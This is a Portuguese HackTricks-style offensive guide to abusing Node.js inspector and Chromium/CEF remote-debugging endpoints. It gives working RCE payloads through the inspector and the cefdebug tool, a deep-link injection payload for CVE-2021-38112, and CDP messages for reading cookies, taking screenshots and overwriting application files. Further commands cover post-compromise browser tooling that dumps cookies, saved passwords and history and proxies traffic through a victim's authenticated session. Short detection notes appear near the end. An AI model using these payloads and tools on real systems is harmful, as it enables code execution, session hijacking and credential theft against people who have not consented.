# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Abuso do inspetor do Node/depuração do CEF

{{#include ../../banners/hacktricks-training.md}}

Exemplos práticos históricos incluem o tutorial Multimaster e o ataque ao depurador do Visual Studio Code CVE-2019-1414; use-os como contexto específico da versão, em vez de presumir que todos os alvos atuais do Electron ou Chromium exponham as mesmas primitivas.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Informações básicas

[Da documentação](https://nodejs.org/learn/getting-started/debugging): Quando iniciado com a opção `--inspect`, um processo Node.js fica aguardando uma conexão de um cliente de depuração. Por **padrão**, ele ficará aguardando no host e na porta **`127.0.0.1:9229`**. Cada processo também recebe um **UUID** **exclusivo**.<sup>[[4]](#references)</sup>

Os clientes do inspetor precisam conhecer e especificar o endereço do host, a porta e o UUID para se conectar. Uma URL completa terá uma aparência semelhante a `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Como o **depurador tem acesso total ao ambiente de execução do Node.js**, um agente mal-intencionado capaz de se conectar a essa porta pode conseguir executar código arbitrário em nome do processo Node.js (**possível escalonamento de privilégios**).<sup>[[4]](#references)</sup>

Há várias maneiras de iniciar um inspetor:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Ao iniciar um processo com inspeção habilitada, algo assim será exibido:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Processos baseados no **CEF** (**Chromium Embedded Framework**) podem expor um depurador com `--remote-debugging-port=9222`. Isso expõe o navegador por meio do [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/), em vez de um inspetor do Node.js; portanto, por padrão, cargas úteis baseadas em `process` do Node.js não são diretamente aplicáveis.<sup>[[2]](#references)[[5]](#references)</sup>

Ao iniciar um navegador em modo de depuração, algo assim será exibido:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Enumerar e controlar um endpoint CDP

Os endpoints HTTP de descoberta distinguem o WebSocket do **navegador** dos WebSockets de **alvos** individuais (aba, worker, extensão etc.). Consulte `/json/version` para obter o endpoint do navegador e `/json/list` para obter os alvos; os valores de `webSocketDebuggerUrl` retornados podem então ser controlados diretamente com mensagens semelhantes a JSON-RPC do CDP.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Por exemplo, conecte-se com `websocat "$BROWSER_WS"` e envie `{"id":1,"method":"Target.getTargets"}` ou `{"id":2,"method":"Storage.getCookies"}`. Em um alvo de página (`websocat "$PAGE_WS"`), `Runtime.evaluate` é executado nesse processo de renderização e `Page.captureScreenshot` retorna uma captura de tela codificada em base64. `document.cookie` não pode revelar cookies `HttpOnly`, enquanto `Storage.getCookies` solicita ao navegador o armazenamento de cookies.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Navegadores, WebSockets e política de mesma origem <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Sites abertos em um navegador da Web podem fazer solicitações WebSocket e HTTP segundo o modelo de segurança do navegador. Uma **conexão HTTP inicial** é necessária para **obter um ID de sessão de depuração exclusivo**. A **política de mesma origem** **impede** que sites façam **essa conexão HTTP**. Para aumentar a segurança contra [**ataques de DNS rebinding**](https://en.wikipedia.org/wiki/DNS_rebinding), o Node.js verifica se os cabeçalhos **'Host'** da conexão especificam precisamente um **endereço IP** ou **`localhost`** .<sup>[[4]](#references)</sup>

> [!TIP]
> Estas **medidas de segurança impedem explorar o inspetor** para executar código **simplesmente enviando uma solicitação HTTP** (o que poderia ser feito explorando uma vulnerabilidade de SSRF).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Iniciar o inspetor em processos em execução

Você pode enviar o **sinal SIGUSR1** a um processo Node.js em execução para fazê-lo **iniciar o inspetor** na porta padrão. No entanto, observe que você precisa ter privilégios suficientes; assim, isso pode conceder **acesso privilegiado às informações contidas no processo** , mas não uma escalada direta de privilégios.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Isso é útil em contêineres porque **encerrar o processo e iniciar outro** com `--inspect` **não é uma opção** , pois o **contêiner** será **encerrado** junto com o processo.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Conectar-se ao inspetor/depurador

Para se conectar a um **navegador baseado no Chromium**, é possível acessar os URLs `chrome://inspect` ou `edge://inspect` para o Chrome ou o Edge, respectivamente. Ao clicar no botão Configurar, verifique se o **host e a porta de destino** estão listados corretamente. A imagem mostra um exemplo de execução remota de código (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Depois, aparecerá um URL para acessar o depurador. Por exemplo: ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - Conectar-se ao inspetor/depurador: Para se conectar a um navegador baseado no Chromium,...](<../../images/image (674).png>)

Usando a **linha de comando** , você pode se conectar a um depurador/inspetor com:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

A ferramenta [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) permite **encontrar inspetores** em execução localmente e **injetar código** neles.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Observe que **os exploits de RCE do Node.js não funcionarão** se você estiver conectado a um navegador por meio do [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) (é preciso consultar a API para encontrar coisas interessantes para fazer com ela).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE no depurador/inspetor do Node.js

> [!TIP]
> Se você chegou aqui procurando saber como obter [**RCE a partir de uma XSS no Electron, consulte esta página.**](../../desktop-application-security/electron-desktop-apps/index.html)

Algumas formas comuns de obter **RCE** quando é possível **conectar-se** a um **inspetor** do Node consistem em usar algo como (parece que isso **não funcionará em uma conexão com o protocolo Chrome DevTools**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Cargas úteis do Chrome DevTools Protocol

Você pode consultar a API aqui: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
Nesta seção, vou apenas listar coisas interessantes que encontrei e que as pessoas usaram para explorar esse protocolo.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Restrição ao perfil padrão a partir do Chrome 136

A partir do **Chrome 136**, o Chrome ignora `--remote-debugging-port` e `--remote-debugging-pipe` quando eles têm como alvo o **diretório de dados padrão do Chrome**. A opção deve ser combinada com um `--user-data-dir` não padrão, cuja chave de criptografia separada e estado isolado do navegador impedem que a simples técnica baseada em opções exponha o perfil normal autenticado do usuário. Não se deve presumir que essa restrição específica do Chrome também se aplique a versões mais antigas do Chrome, ao Chrome for Testing, a aplicativos Electron/CEF ou a outras variantes do Chromium sem verificação.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Portanto, ver um processo atual do Chrome iniciado apenas com `--remote-debugging-port` **não** prova que o CDP foi ativado. Confirme o listener e `/json/version`, e determine qual perfil está realmente associado a ele.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Injeção de parâmetros por meio de links profundos

No [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/), a Rhino Security descobriu que um aplicativo baseado em CEF **registrou um UR**I personalizado no sistema (workspaces://index.html) que recebia o URI completo e, em seguida, **iniciava o aplicativ**o baseado em CEF com uma configuração parcialmente construída a partir desse URI.<sup>[[8]](#references)</sup>

Descobriu-se que os parâmetros do URI eram decodificados como URL e usados para iniciar o aplicativo baseado em CEF, permitindo que um usuário **injetasse** a flag **`--gpu-launcher`** na **linha de comando** e executasse comandos arbitrários.<sup>[[8]](#references)</sup>

Assim, uma carga útil como:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

Executará um calc.exe.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Substituição de arquivos

Altere a pasta onde os **arquivos baixados serão salvos** e baixe um arquivo para **substituir** o **código-fonte** usado com frequência pelo aplicativo pelo seu **código malicioso**.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE e exfiltração via WebDriver

A STAR Labs demonstrou que serviços WebDriver/CDP expostos podem permitir a leitura arbitrária de arquivos e RCE; em algumas configurações, o DNS rebinding pode completar a cadeia de exploração.<sup>[[9]](#references)</sup>

O serviço WebDriver do ChromeDriver é distinto do Chrome DevTools/CDP. A capacidade [`goog:chromeOptions.binary`](https://developer.chrome.com/docs/chromedriver/capabilities) seleciona o executável do navegador iniciado para uma nova sessão. Se um chamador sem privilégios puder acessar um serviço ChromeDriver executado como root e enviar uma sessão com um caminho de executável controlado por ele, essa inicialização poderá ultrapassar o limite de privilégios do serviço. Uma resposta vazia de `/sessions` não determina se é possível criar novas sessões. Inspecione o proprietário do processo, a acessibilidade real do listener, a autorização de sessões, o acesso ao executável e o confinamento antes de concluir que esse caminho pode ser usado; apenas o nome do processo ou a porta normalmente usada não são suficientes. As [orientações de segurança do Google](https://developer.chrome.com/docs/chromedriver/security-considerations) recomendam executar o ChromeDriver com uma conta sem privilégios. A enumeração passiva não deve criar uma sessão WebDriver.

Para outros casos históricos de automação de navegadores e segurança do Chromium, consulte o relatório do Counter WebDriver e os problemas 773, 1742 e 1944 do Project Zero.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Ativação do CDP em um processo Chromium em execução

A restrição do perfil padrão do Chrome bloqueia apenas o caminho de ativação pela linha de comando. Com acesso suficiente, como o mesmo usuário, para manipular o processo do navegador, o [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) original e o [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) do Cobalt Strike invocam o símbolo não exportado do Chromium `content::DevToolsAgentHost::StartRemoteDebuggingServer` dentro do processo já em execução `chrome.exe` ou `msedge.exe`. O endpoint, portanto, pertence ao perfil real, preservando suas abas, extensões, cookies e estado autenticado.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

Para processos x64 comuns do Chrome/Edge, o BOF encontra a janela do navegador e o `chrome.dll`/`msedge.dll` carregado, examina o PE remoto em busca de assinaturas mascaradas, aloca stubs e um bloco de contexto, substitui temporariamente o procedimento da janela, e despacha a chamada final na **thread de interface do usuário** do navegador. As entradas de tempo de execução relevantes são `StartRemoteDebuggingServer`, o `operator new` do Chromium, `TCPServerSocketFactory::CreateForHttpServer` e a vtable da fábrica. A execução é interrompida, a menos que cada assinatura obrigatória tenha uma correspondência única.<sup>[[15]](#references)[[16]](#references)</sup>

O BOF aceita um modo de navegador e uma porta opcional. Em seguida, seu script auxiliar pode verificar o endpoint e coletar cookies; `chrome-iso` é um caminho separado para o limite de Isolamento de Processos do Windows do Chrome.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

O caminho `chrome-iso` usa apenas identificadores de processo isolado com permissões limitadas a consultas. Ele identifica o `chrome.dll` instalado cujo tamanho da imagem PE corresponde ao do processo em execução, resolve os símbolos a partir dessa imagem local, e usa o mecanismo de despacho `WindowImpl` do Chromium, além de `WM_COPYDATA` síncrono e de um hook User32 de imagem existente para alcançar a thread de interface do usuário.<sup>[[16]](#references)</sup>

> [!WARNING]
> Esta é uma técnica de **manipulação do processo do navegador após o comprometimento** , não um bypass de rede sem autenticação. Ela depende da versão, pois os símbolos C++ relevantes não são exportados e podem mudar após atualizações do navegador.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Atualizar assinaturas após atualizações do navegador

Use a versão exata de `chrome.dll` ou `msedge.dll` instalada no alvo e o PDB correspondente. O `symchk.exe` do Windows SDK baixa os símbolos; em seguida, os scripts do repositório localizam `StartRemoteDebuggingServer`, derivam as entradas do alocador/fábrica de sockets ou validam cada assinatura incorporada no BOF.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Um resultado sem correspondências ou com várias correspondências não deve ser substituído por um endereço arbitrário. Se um padrão conhecido de `operator new` ou `CreateForHttpServer` tiver mudado demais para servir de base a uma nova máscara, use `pe_signature_finder.py` com o PDB para inspecionar esse símbolo e derivar uma sequência de bytes única no módulo alvo.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Extração do navegador autenticado com CDP Toolkit

Esta técnica não descriptografa offline a Criptografia Vinculada ao Aplicativo (ABE) nem remove a vinculação ao dispositivo. Em vez disso, trata o navegador legítimo como um **oráculo de descriptografia e proxy de interação autenticada**: `Storage.getCookies` solicita ao navegador em execução seu armazenamento de cookies, enquanto os fluxos de navegação/captura de tela mantêm as solicitações, o armazenamento, a autenticação corporativa e o comportamento vinculado ao dispositivo dentro do navegador existente da vítima.<sup>[[17]](#references)[[18]](#references)</sup>

Após encaminhar o listener CDP de loopback pelo pivô do operador, o [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) pode enumerar e coletar artefatos comuns.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` e `tabs screenshot` são, em sua maioria, wrappers de `/json/version`, da lista de alvos, de `Storage.getCookies` e de `Page.captureScreenshot`. Já o histórico, os favoritos, as extensões e os metadados de senhas exigem um alvo WebUI temporário `chrome://`/`edge://`: o toolkit aguarda a renderização da interface, inspeciona seu modelo ou DOM, coleta o resultado e fecha o alvo.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` vai além: abre a origem real dos logins salvos, posiciona o foco em um campo de credencial, seleciona a sugestão nativa de preenchimento automático usando eventos de entrada CDP e lê os valores preenchidos. A origem/porta/caminho deve corresponder de perto ao realm da senha salva; o modo visível é o padrão confiável, pois a janela de sugestões é uma interface nativa do navegador.<sup>[[17]](#references)[[18]](#references)</sup>

Para interação ao vivo, `browser-takeover screencast` transmite quadros e envia entrada para um alvo real (inclusive em modos de segundo plano ou fora da tela). `browser-takeover proxy`, por sua vez, aceita `CONNECT` HTTP e HTTPS localmente e faz solicitações upstream por meio de alvos ocultos do Chrome, recorrendo a abas em segundo plano quando os alvos ocultos não estão disponíveis; isso preserva o contexto de rede/autenticação da vítima, mas é menos fiel para aplicações complexas do lado do cliente, pois o navegador do operador renderiza o conteúdo retornado.<sup>[[17]](#references)[[18]](#references)</sup>

Para detecção, não confie apenas na telemetria da linha de comando `--remote-debugging-*`: correlacione também identificadores incomuns e operações de memória em processos do navegador (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, criação de threads), injeção de DLL e sockets de escuta inesperados no loopback pertencentes ao Chrome/Edge.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Pós-exploração

Em um ambiente real e **após comprometer** um PC de usuário que utiliza um navegador baseado em Chromium, uma técnica histórica consistia em reiniciar o navegador com a depuração ativada e encaminhar a porta de loopback. Isso pode expor o estado de navegação da vítima em produtos/versões que ainda aceitam o perfil selecionado, mas o Chrome 136+ não permite fazer isso com o diretório de dados padrão.<sup>[[7]](#references)[[14]](#references)</sup>

O comando original de reinicialização é preservado abaixo para alvos antigos/específicos de versão. O segundo comando é a forma compatível com as versões atuais do Chrome, mas cria um perfil isolado em vez de reabrir o estado autenticado normal da vítima.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Para obter informações sobre reinicialização do Chromium, extensões e técnicas de CDP específicas para macOS, consulte [Injeção de Chromium no macOS](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [HackTheBox - Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - Ferramenta de inspeção e exploração do depurador CEF/Chromium](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: Execução remota de código no Visual Studio Code via depurador do Chrome DevTools](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Guia de depuração do Node.js - Primeiros passos](https://nodejs.org/learn/getting-started/debugging)
- [5] [Protocolo do Chrome DevTools](https://chromedevtools.github.io/devtools-protocol/)
- [6] [Relato do corCTF 2021 - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Pós-exploração: abusando do recurso de depuração do Chrome para observar e controlar remotamente sessões de navegação](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: execução remota de código no AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Está falando comigo? - RCE via WebDriver usando DNS rebinding e CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Contra o WebDriver - De bot a RCE](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Problema 773 do Google Project Zero (rastreador de bugs do Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Problema 1742 do Google Project Zero (rastreador de bugs do Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Problema 1944 do Google Project Zero (rastreador de bugs do Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Alterações nas opções de depuração remota para melhorar a segurança - Chrome para desenvolvedores](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Injetando CDP em um navegador Edge em execução: uma análise aprofundada da instrumentação de navegadores em tempo de execução](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - O retorno do Monstro dos Cookies](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
